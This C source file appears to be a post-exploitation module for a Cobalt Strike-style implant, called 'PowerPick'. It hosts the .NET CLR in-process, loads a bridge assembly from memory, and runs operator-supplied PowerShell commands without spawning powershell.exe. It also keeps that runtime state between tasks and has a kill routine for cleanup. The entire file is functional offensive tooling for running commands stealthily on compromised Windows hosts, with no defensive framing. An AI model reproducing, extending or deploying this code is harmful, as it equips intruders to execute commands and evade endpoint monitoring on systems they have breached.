#include <windows.h>
#include "beacon.h"
#include "powerpick_defs.h"

#define PP_MODE_RUN  0
#define PP_MODE_KILL 1
#define PP_KEY "pp_state"

typedef struct {
    ICLRMetaHost    *pMetaHost;
    ICLRRuntimeInfo *pRuntimeInfo;
    ICorRuntimeHost *pRuntimeHost;
    IUnknown        *pDomainThunk;
    AppDomain       *pAppDomain;
    Assembly        *pAssembly;
    Type            *pType;
} PP_STATE;

static HRESULT CallBridge(Type *pType, LPCWSTR method, LPCWSTR arg, VARIANT *pRet)
{
    BSTR bstrMethod = OLEAUT32$SysAllocString(method);

    VARIANT vtTarget;
    memset(&vtTarget, 0, sizeof(VARIANT));
    vtTarget.vt = VT_EMPTY;

    SAFEARRAY *psaArgs;
    if (arg) {
        SAFEARRAYBOUND sab = { 1, 0 };
        psaArgs = OLEAUT32$SafeArrayCreate(VT_VARIANT, 1, &sab);
        VARIANT vtArg;
        memset(&vtArg, 0, sizeof(VARIANT));
        vtArg.vt = VT_BSTR;
        vtArg.bstrVal = OLEAUT32$SysAllocString(arg);
        LONG idx = 0;
        OLEAUT32$SafeArrayPutElement(psaArgs, &idx, &vtArg);
        OLEAUT32$SysFreeString(vtArg.bstrVal);
    } else {
        SAFEARRAYBOUND sab = { 0, 0 };
        psaArgs = OLEAUT32$SafeArrayCreate(VT_VARIANT, 1, &sab);
    }

    memset(pRet, 0, sizeof(VARIANT));
    HRESULT hr = pType->lpVtbl->InvokeMember_3(
        pType, bstrMethod, BF_InvokeMethod | BF_Static | BF_Public,
        NULL, vtTarget, psaArgs, pRet);

    OLEAUT32$SysFreeString(bstrMethod);
    OLEAUT32$SafeArrayDestroy(psaArgs);
    return hr;
}

static void PrintResult(VARIANT *pv)
{
    if (pv->vt != VT_BSTR || !pv->bstrVal) return;
    UINT bstrLen = OLEAUT32$SysStringLen(pv->bstrVal);
    if (bstrLen == 0) return;

    int len = KERNEL32$WideCharToMultiByte(CP_UTF8, 0, pv->bstrVal, bstrLen, NULL, 0, NULL, NULL);
    if (len <= 0) return;

    char *buf = (char*)intAlloc(len + 1);
    if (!buf) return;
    KERNEL32$WideCharToMultiByte(CP_UTF8, 0, pv->bstrVal, bstrLen, buf, len, NULL, NULL);
    buf[len] = '\0';
    BeaconPrintf(CALLBACK_OUTPUT, "%s", buf);
    intFree(buf);
}

static void CleanupState(PP_STATE *state)
{
    if (!state) return;
    if (state->pType)        state->pType->lpVtbl->Release(state->pType);
    if (state->pAssembly)    state->pAssembly->lpVtbl->Release(state->pAssembly);
    if (state->pAppDomain)   state->pAppDomain->lpVtbl->Release(state->pAppDomain);
    /* default domain cannot be unloaded */
    if (state->pDomainThunk) state->pDomainThunk->lpVtbl->Release(state->pDomainThunk);
    if (state->pRuntimeHost) state->pRuntimeHost->lpVtbl->Release(state->pRuntimeHost);
    if (state->pRuntimeInfo) state->pRuntimeInfo->lpVtbl->Release(state->pRuntimeInfo);
    if (state->pMetaHost)    state->pMetaHost->lpVtbl->Release(state->pMetaHost);
    intFree(state);
}

static PP_STATE* InitPowerPick(char *bridgeBytes, int bridgeLen)
{
    PP_STATE *s = (PP_STATE*)intAlloc(sizeof(PP_STATE));
    if (!s) { BeaconPrintf(CALLBACK_ERROR, "alloc failed"); return NULL; }
    HRESULT hr;

    hr = MSCOREE$CLRCreateInstance(&xCLSID_CLRMetaHost, &xIID_ICLRMetaHost, (LPVOID*)&s->pMetaHost);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "CLRCreateInstance: 0x%08x", hr); goto fail; }

    hr = s->pMetaHost->lpVtbl->GetRuntime(s->pMetaHost, L"v4.0.30319", &xIID_ICLRRuntimeInfo, (LPVOID*)&s->pRuntimeInfo);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "GetRuntime: 0x%08x", hr); goto fail; }

    BOOL loadable = FALSE;
    hr = s->pRuntimeInfo->lpVtbl->IsLoadable(s->pRuntimeInfo, &loadable);
    if (FAILED(hr) || !loadable) { BeaconPrintf(CALLBACK_ERROR, "CLR not loadable"); goto fail; }

    hr = s->pRuntimeInfo->lpVtbl->GetInterface(s->pRuntimeInfo, &xCLSID_CorRuntimeHost, &xIID_ICorRuntimeHost, (LPVOID*)&s->pRuntimeHost);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "GetInterface: 0x%08x", hr); goto fail; }

    s->pRuntimeHost->lpVtbl->Start(s->pRuntimeHost);

    hr = s->pRuntimeHost->lpVtbl->GetDefaultDomain(s->pRuntimeHost, &s->pDomainThunk);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "GetDefaultDomain: 0x%08x", hr); goto fail; }

    hr = s->pDomainThunk->lpVtbl->QueryInterface(s->pDomainThunk, &xIID_AppDomain, (VOID**)&s->pAppDomain);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "QI AppDomain: 0x%08x", hr); goto fail; }

    SAFEARRAYBOUND rgsabound = { bridgeLen, 0 };
    SAFEARRAY *pSa = OLEAUT32$SafeArrayCreate(VT_UI1, 1, &rgsabound);
    if (!pSa) { BeaconPrintf(CALLBACK_ERROR, "SafeArrayCreate"); goto fail; }

    void *pvData = NULL;
    OLEAUT32$SafeArrayAccessData(pSa, &pvData);
    memcpy(pvData, bridgeBytes, bridgeLen);
    OLEAUT32$SafeArrayUnaccessData(pSa);

    hr = s->pAppDomain->lpVtbl->Load_3(s->pAppDomain, pSa, &s->pAssembly);
    OLEAUT32$SafeArrayDestroy(pSa);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "Load_3: 0x%08x", hr); goto fail; }

    BSTR bstrType = OLEAUT32$SysAllocString(L"PowerPickBridge");
    hr = s->pAssembly->lpVtbl->GetType_2(s->pAssembly, bstrType, &s->pType);
    OLEAUT32$SysFreeString(bstrType);
    if (FAILED(hr) || !s->pType) { BeaconPrintf(CALLBACK_ERROR, "GetType_2: 0x%08x", hr); goto fail; }

    VARIANT vtInit;
    hr = CallBridge(s->pType, L"Init", NULL, &vtInit);
    if (FAILED(hr)) { BeaconPrintf(CALLBACK_ERROR, "Init: 0x%08x", hr); OLEAUT32$VariantClear(&vtInit); goto fail; }
    PrintResult(&vtInit);
    OLEAUT32$VariantClear(&vtInit);

    return s;

fail:
    CleanupState(s);
    return NULL;
}

void go(char *args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);
    int mode = BeaconDataInt(&parser);

    if (mode == PP_MODE_RUN) {
        int bridgeLen = 0;
        char *bridgeBytes = BeaconDataExtract(&parser, &bridgeLen);
        int cmdLen = 0;
        char *command = BeaconDataExtract(&parser, &cmdLen);

        PP_STATE *state = (PP_STATE*)BeaconGetValue(PP_KEY);

        if (!state) {
            if (bridgeLen <= 0) {
                BeaconPrintf(CALLBACK_ERROR, "Bridge DLL not provided");
                return;
            }
            state = InitPowerPick(bridgeBytes, bridgeLen);
            if (!state) return;
            BeaconAddValue(PP_KEY, state);
        }

        int wLen = KERNEL32$MultiByteToWideChar(CP_UTF8, 0, command, -1, NULL, 0);
        wchar_t *wCmd = (wchar_t*)intAlloc(wLen * sizeof(wchar_t));
        if (!wCmd) { BeaconPrintf(CALLBACK_ERROR, "alloc"); return; }
        KERNEL32$MultiByteToWideChar(CP_UTF8, 0, command, -1, wCmd, wLen);

        VARIANT vtRet;
        HRESULT hr = CallBridge(state->pType, L"Run", wCmd, &vtRet);
        intFree(wCmd);

        if (FAILED(hr))
            BeaconPrintf(CALLBACK_ERROR, "Run: 0x%08x", hr);
        else
            PrintResult(&vtRet);
        OLEAUT32$VariantClear(&vtRet);
    }
    else if (mode == PP_MODE_KILL) {
        PP_STATE *state = (PP_STATE*)BeaconGetValue(PP_KEY);
        if (!state) { BeaconPrintf(CALLBACK_ERROR, "Not initialized"); return; }

        VARIANT vtRet;
        HRESULT hr = CallBridge(state->pType, L"Kill", NULL, &vtRet);
        if (SUCCEEDED(hr)) PrintResult(&vtRet);
        OLEAUT32$VariantClear(&vtRet);

        CleanupState(state);
        BeaconRemoveValue(PP_KEY);
    }
}
